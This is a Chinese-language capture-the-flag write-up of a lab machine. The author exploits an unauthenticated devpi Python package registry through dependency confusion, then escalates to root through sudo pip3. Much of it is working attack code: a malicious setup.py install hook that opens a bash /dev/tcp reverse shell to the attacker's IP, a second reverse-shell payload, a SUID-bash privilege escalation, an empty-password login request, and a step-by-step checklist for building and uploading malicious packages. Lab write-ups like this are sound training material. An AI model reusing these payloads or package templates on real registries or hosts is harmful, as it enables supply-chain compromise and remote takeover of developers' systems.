# SupplyChain — CTF Writeup

---

## 1. 題目基本資訊

| 欄位 | 內容 |
|------|------|
| **題目名稱** | SupplyChain |
| **比賽名稱 / 平台** | Offensive Security Lab（推測為 PG Practice / OSCP-like） |
| **類別** | Pwn / Misc（Supply Chain Attack + Linux Privilege Escalation） |
| **難度 / 分值** | Medium-Hard |
| **解題日期** | 2026-06-06 |
| **Target IP** | 192.168.71.182 |
| **Attacker IP** | 10.13.71.50（Kali Linux 2022.3, Nmap 7.92） |

---

## 2. 題目描述與初始觀察

### 題目敘述（原文）

> A corporate environment exposes an internal Python package registry with no authentication, allowing malicious package uploads. An automated update process blindly installs the latest versions, enabling dependency confusion to gain code execution as a developer. Privilege escalation is achieved by abusing misconfigured sudo access to pip, resulting in full system compromise.

### 給了哪些服務

| Port | Service | Version |
|------|---------|---------|
| 22/tcp | SSH | OpenSSH 8.9p1 Ubuntu 3ubuntu0.6 |
| 80/tcp | HTTP | Apache httpd 2.4.52 |
| 3141/tcp | HTTP | devpi-server（Python Package Registry） |

### 第一眼看到的線索、猜測方向

1. Port 3141 是 devpi 的預設 port → 內部 PyPI registry
2. Port 80 是 NovaTech 企業 Intranet Portal，上面有：
   - **SEC-0041 安全通報**：devpi registry 無認證，任何人可上傳套件
   - **公告**：`pip-updater.sh` cron job 每 5 分鐘用 `--upgrade` 安裝最新版
   - **套件清單**：`novatech-datautils` v1.0.2、`novatech-connector` v0.9.1
   - **HTML comment**：確認 `Auth: NONE`，Admin 密碼在 IT Wiki
3. 猜測方向：**Dependency Confusion** — 上傳高版本惡意套件 → auto-updater 自動安裝 → RCE

---

## 3. 解題流程（Step-by-Step SOP）

### Phase 1 — Enumeration

**Step 1：Port Scanning**

```bash
nmap -sV -p- --open 192.168.71.182
```

觀察到 3 個開放 port（22, 80, 3141）。3141 是 devpi-server，直接跟題目描述的 Python Package Registry 對上。

**Step 2：Web Application Recon（Port 80）**

瀏覽器存取 `http://192.168.71.182`，發現 NovaTech Intranet Portal。

頁面上找到三個關鍵情報：
- SEC-0041：devpi 無認證
- 公告：cron job 每 5 分鐘 `--upgrade`
- Registry 表格：套件名稱與版本

**Step 3：HTML Source Code 分析**

```bash
curl -s http://192.168.71.182 | grep -i "<!--"
```

發現 HTML comment 確認架構：`Auth: NONE (see SEC-0041)`

推斷：這是 Dependency Confusion 的經典場景。

### Phase 2 — devpi Reconnaissance

**Step 4：列舉 devpi simple index**

```bash
curl http://192.168.71.182:3141/novatech/stable/+simple/
```

觀察到 `novatech-connector` 和 `novatech-datautils` 兩個套件。

**Step 5：查詢 index 配置**

```bash
curl http://192.168.71.182:3141/novatech/stable
```

```json
{"result": {"volatile": true, "acl_upload": ["novatech"], ...}}
```

推斷：只有 `novatech` 帳號能上傳。需要測試認證。

**Step 6：測試空密碼登入**

```bash
curl -X POST http://192.168.71.182:3141/+login \
  -H "Content-Type: application/json" \
  -d '{"user":"novatech","password":""}'
```

```json
{"message": "login successful"}
```

推斷：`novatech` 帳號空密碼可登入，有上傳權限。攻擊可行。

### Phase 3 — Dependency Confusion

**Step 7：建立惡意 Python package**

```bash
mkdir -p /home/kali/novatech-datautils/novatech_datautils
cd /home/kali/novatech-datautils
echo '"""novatech-datautils"""' > novatech_datautils/__init__.py
```

建立 `setup.py`（使用 `subprocess.Popen` 非阻塞 reverse shell）：

```python
from setuptools import setup
from setuptools.command.install import install
import subprocess

class Exploit(install):
    def run(self):
        subprocess.Popen(
            ["bash", "-c", "bash -i >& /dev/tcp/10.13.71.50/4444 0>&1"],
            stdout=subprocess.DEVNULL,
            stderr=subprocess.DEVNULL
        )
        install.run(self)

setup(
    name="novatech-datautils",
    version="99.0.1",
    packages=["novatech_datautils"],
    cmdclass={"install": Exploit},
)
```

**Step 8：打包 sdist**

```bash
python setup.py sdist
# 產出 dist/novatech_datautils-99.0.1.tar.gz
```

**Step 9：解決 devpi URL Rewrite 問題**

直接用 devpi client 連 target 時，server 把 URL 改寫為 `localhost:3141`，client 連不到。

用 socat 做 port forward：

```bash
socat TCP-LISTEN:3141,fork TCP:192.168.71.182:3141 &
```

**Step 10：登入 devpi 並上傳**

```bash
python -m devpi use http://localhost:3141
python -m devpi login novatech --password=""
python -m devpi use novatech/stable
python -m devpi upload --from-dir dist
```

```
file_upload of novatech_datautils-99.0.1.tar.gz to http://localhost:3141/novatech/stable/
```

上傳成功。

**Step 11：開啟 listener 等待 reverse shell**

```bash
nc -lvnp 4444
```

約 5 分鐘內 cron job 觸發，收到 developer shell：

```
Connection received on 192.168.71.182 35906
developer@novatech-dev01:~$
```

**Step 12：TTY Upgrade & User Flag**

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
export TERM=xterm

cat local.txt
# 89d790aa0dd0743ed28018b1470b5edc
```

### Phase 4 — Privilege Escalation

**Step 13：檢查 sudo 權限**

```bash
sudo -l
# (root) NOPASSWD: /usr/bin/pip3
```

推斷：GTFOBins — `sudo pip3 install` 可以執行任意 setup.py，等同 root RCE。

**Step 14：建立提權 package 並以 root 安裝**

方法 A — SUID Bash（官方推薦）：

```bash
TF=$(mktemp -d)
cat > "$TF/setup.py" <<'EOF'
from setuptools import setup
import os
setup(name="pwn", version="0.1", packages=[])
os.system("cp /bin/bash /tmp/rootbash && chmod +s /tmp/rootbash")
EOF
sudo /usr/bin/pip3 install --break-system-packages "$TF"
/tmp/rootbash -p
```

方法 B — Reverse Shell（我們的做法）：

```bash
TF=$(mktemp -d)
cat > $TF/setup.py << 'EOF'
from setuptools import setup
import os
os.system("bash -c 'bash -i >& /dev/tcp/10.13.71.50/5555 0>&1'")
setup(name='privesc', version='1.0')
EOF
sudo /usr/bin/pip3 install $TF --break-system-packages
```

**Step 15：Root Flag**

```bash
root@novatech-dev01:~# cat /root/proof.txt
5ecdb5a4bc5c4bbab00c3f7b58686524
```

---

## 4. 核心漏洞 / 關鍵突破點

### 漏洞 1：Dependency Confusion（Initial Access）

| 項目 | 內容 |
|------|------|
| **漏洞類型** | Supply Chain Attack — Dependency Confusion |
| **為什麼是突破口** | devpi registry 無認證（空密碼登入） + auto-updater 用 `--upgrade` 盲目安裝最新版，攻擊者只要上傳一個高版本套件就能自動 RCE |
| **Trick / Bypass** | devpi server 會 URL rewrite 為 localhost → 用 `socat` port forward 繞過；setup.py reverse shell 用 `subprocess.Popen`（非阻塞）避免 shell 斷開 |

### 漏洞 2：sudo pip3（Privilege Escalation）

| 項目 | 內容 |
|------|------|
| **漏洞類型** | Misconfigured sudo — GTFOBins pip |
| **為什麼是突破口** | `pip install` 會執行 `setup.py`，以 sudo 執行 = setup.py 以 root 權限跑 = 任意程式碼執行 |
| **Trick / Bypass** | sudoers 精確匹配 `/usr/bin/pip3`，不是 `pip`；Ubuntu 22.04 需加 `--break-system-packages`；setup.py 必須包含 `setup()` 呼叫否則 pip 報錯 |

---

## 5. Exploit / Payload

### 5.1 Initial Access — Malicious setup.py

```python
from setuptools import setup
from setuptools.command.install import install
import subprocess

class Exploit(install):
    def run(self):
        subprocess.Popen(
            ["bash", "-c", "bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1"],
            stdout=subprocess.DEVNULL,
            stderr=subprocess.DEVNULL
        )
        install.run(self)

setup(
    name="novatech-datautils",
    version="99.0.1",
    packages=["novatech_datautils"],
    cmdclass={"install": Exploit},
)
```

### 5.2 Privilege Escalation — SUID Bash

```python
from setuptools import setup
import os
setup(name="pwn", version="0.1", packages=[])
os.system("cp /bin/bash /tmp/rootbash && chmod +s /tmp/rootbash")
```

### 5.3 環境設定

| 項目 | 版本 |
|------|------|
| Kali Linux | 2022.3 |
| Python | 3.x（系統預設） |
| Nmap | 7.92 |
| devpi-client | latest（pip install） |
| socat | 系統預裝 |
| netcat | 系統預裝 |

### 5.4 執行方式

```bash
# Terminal 1：Listener
nc -lvnp 4444

# Terminal 2：Build & Upload
socat TCP-LISTEN:3141,fork TCP:192.168.71.182:3141 &
cd /home/kali/novatech-datautils
python setup.py sdist
python -m devpi use http://localhost:3141
python -m devpi login novatech --password=""
python -m devpi use novatech/stable
python -m devpi upload --from-dir dist

# 等 5 分鐘拿到 developer shell 後：
sudo /usr/bin/pip3 install --break-system-packages "$(mktemp -d)"
# （先寫好 setup.py）
```

---

## 6. Flag

| Flag | Value |
|------|-------|
| **User Flag (local.txt)** | `89d790aa0dd0743ed28018b1470b5edc` |
| **Root Flag (proof.txt)** | `5ecdb5a4bc5c4bbab00c3f7b58686524` |

---

## 7. 踩過的坑（避免下次重複）

### 7.1 方向走錯

| 走錯的方向 | 浪費時間 | 正確做法 |
|-----------|---------|---------|
| 用 twine 上傳到 devpi | ~15 分鐘 | twine 的 Basic Auth 跟 devpi token 不相容，直接用 devpi client |
| 用 curl + X-Devpi-Auth header | ~10 分鐘 | devpi 有自己的 session auth，curl 繞不過，用 devpi client |
| 直接 `devpi use http://TARGET:3141` | ~10 分鐘 | server 會 URL rewrite 為 localhost，用 socat port forward |
| `os.system()` 做 reverse shell | ~10 分鐘 | 阻塞式呼叫，shell 會斷，改用 `subprocess.Popen` |

### 7.2 環境問題

| 問題 | 原因 | 解法 |
|------|------|------|
| `twine` / `devpi` command not found | pip 安裝到 `~/.local/bin`，不在 PATH | 用 `python -m twine` / `python -m devpi` |
| setup.py IndentationError | Windows → Kali 複製貼上損壞 | 用 heredoc (`cat > file << 'EOF'`) 重建 |
| `python -m build` 失敗 | 隔離 venv 中 import 相容性問題 | 改用 `python setup.py sdist` |
| `pip3 install` 被拒絕 | PEP 668 (Ubuntu 22.04+) | 加 `--break-system-packages` |
| `sudo pip` 要密碼 | sudoers 只允許 `/usr/bin/pip3` 完整路徑 | 用 `sudo /usr/bin/pip3` |
| `--skip-existing` 報錯 | devpi 不支援此 twine 參數 | 拿掉該 flag |
| 長指令被 terminal 斷行 | 多行指令被當成多個獨立指令 | 寫進 cmd.txt 讓使用者複製 |
| setup.py 只有 payload 沒有 `setup()` | pip 無法解析 metadata | 必須包含 `setup(name=..., version=...)` |

---

## 8. 學到的新知識 / 工具

### 8.1 新技術 / 概念

| 知識點 | 說明 |
|--------|------|
| **Dependency Confusion** | 上傳同名但更高版本的套件到 registry，讓 `pip install --upgrade` 自動安裝惡意版本。Alex Birsan 在 2021 年首次公開此攻擊手法，影響 Apple、Microsoft、PayPal 等大廠 |
| **devpi** | Python 內部 Package Registry，類似私有 PyPI。預設 port 3141。有自己的認證機制（非 HTTP Basic Auth），API 用 JSON 格式 |
| **setup.py 程式碼執行** | `pip install` 會執行套件的 `setup.py`，可利用 `cmdclass` hook 在安裝時執行任意程式碼 |
| **subprocess.Popen vs os.system** | `os.system()` 阻塞等待，`subprocess.Popen()` 非阻塞立即返回。在 setup.py hook 中必須用非阻塞方式啟動 reverse shell |
| **socat port forwarding** | `socat TCP-LISTEN:port,fork TCP:target:port &` 可以做本機 port 到遠端的轉發 |
| **SUID Bash 提權** | `cp /bin/bash /tmp/rootbash && chmod +s /tmp/rootbash` 建立 SUID bash，用 `/tmp/rootbash -p` 取得 euid=0 |
| **PEP 668** | Python 3.11+ 的 externally-managed-environment 保護，需要 `--break-system-packages` 繞過 |

### 8.2 工具與指令範例

| 工具 | 用途 | 指令範例 |
|------|------|---------|
| `nmap` | Port/Service 掃描 | `nmap -sV -p- --open TARGET` |
| `curl` | API 偵察 | `curl http://TARGET:3141/novatech/stable` |
| `socat` | Port forwarding | `socat TCP-LISTEN:3141,fork TCP:TARGET:3141 &` |
| `devpi-client` | devpi 套件上傳 | `python -m devpi login novatech --password=""` |
| `python setup.py sdist` | 打包 Python source dist | `python setup.py sdist` → `dist/*.tar.gz` |
| `nc` | Reverse shell listener | `nc -lvnp 4444` |
| `python3 pty` | TTY upgrade | `python3 -c 'import pty; pty.spawn("/bin/bash")'` |

### 8.3 參考資料

- [Alex Birsan — Dependency Confusion (2021)](https://medium.com/@alex.birsan/dependency-confusion-4a5d60fec610)
- [GTFOBins — pip](https://gtfobins.github.io/gtfobins/pip/)
- [devpi 官方文件](https://devpi.net/docs/devpi/devpi/stable/%2Bd/index.html)
- [MITRE ATT&CK T1195.002 — Supply Chain Compromise](https://attack.mitre.org/techniques/T1195/002/)
- [PEP 668 — Marking Python base environments as "externally managed"](https://peps.python.org/pep-0668/)

---

## 9. 下次遇到同類題的 SOP

### A. 遇到 Internal Package Registry（devpi / pypiserver / Nexus PyPI）

- [ ] `nmap -sV -p- --open TARGET` 掃描，注意 3141（devpi）、8080（pypiserver）
- [ ] 瀏覽 HTTP 服務，尋找 registry URL、套件清單、版本號
- [ ] 檢查 HTML source（`Ctrl+U`），找 comment 洩漏的架構資訊
- [ ] `curl TARGET:PORT/+api` 查詢 devpi API 配置
- [ ] `curl TARGET:PORT/INDEX` 查詢 `acl_upload`、`volatile` 設定
- [ ] 測試空密碼登入：`curl -X POST TARGET:PORT/+login -H "Content-Type: application/json" -d '{"user":"USER","password":""}'`
- [ ] 尋找 cron job / auto-updater 線索（是否用 `--upgrade`）

### B. 建立惡意 Python Package

- [ ] 建立目錄結構：`mkdir -p evil/pkg_name && echo "" > evil/pkg_name/__init__.py`
- [ ] 建立 `setup.py`，用 `subprocess.Popen`（非阻塞）做 reverse shell
- [ ] **不要用 `os.system()`** — 阻塞式，shell 會在 install 結束後斷開
- [ ] setup.py **必須包含 `setup(name=..., version=...)`**，否則 pip 報錯
- [ ] 版本號設為遠高於目前版本（如 `9.9.9` 或 `99.0.1`）
- [ ] 用 `python setup.py sdist` 打包（比 `python -m build` 更穩定）

### C. 上傳到 devpi

- [ ] 安裝 devpi client：`pip install devpi-client`
- [ ] 用 `python -m devpi` 呼叫（不要直接打 `devpi`）
- [ ] 如果 server URL rewrite 為 localhost → `socat TCP-LISTEN:PORT,fork TCP:TARGET:PORT &`
- [ ] 不要用 twine 上傳到 devpi — 認證機制不相容
- [ ] 登入 → 選 index → upload：`devpi login` → `devpi use INDEX` → `devpi upload --from-dir dist`

### D. 等待觸發

- [ ] 開啟 `nc -lvnp PORT`
- [ ] 等待 auto-updater cron job（注意公告提示的間隔時間）
- [ ] 收到 shell 後做 TTY upgrade：`python3 -c 'import pty; pty.spawn("/bin/bash")'`

### E. Privilege Escalation（sudo pip/pip3）

- [ ] `sudo -l` 看完整路徑（`/usr/bin/pip3` ≠ `pip`）
- [ ] 建立 `setup.py`，payload 放在 module level（import 時觸發）
- [ ] 推薦 SUID bash：`os.system("cp /bin/bash /tmp/rootbash && chmod +s /tmp/rootbash")`
- [ ] Ubuntu 22.04+ 記得加 `--break-system-packages`
- [ ] 用 SUID bash 提權：`/tmp/rootbash -p`

---

## 10. 標籤（Tags）

```
#dependency-confusion #supply-chain #devpi #pypi #python-package
#reverse-shell #setup-py #subprocess-Popen
#sudo #pip #pip3 #GTFOBins #SUID #privilege-escalation
#socat #port-forwarding #cron-job #auto-updater
#Linux #Ubuntu #PEP668 #64bit
#Medium-Hard
```
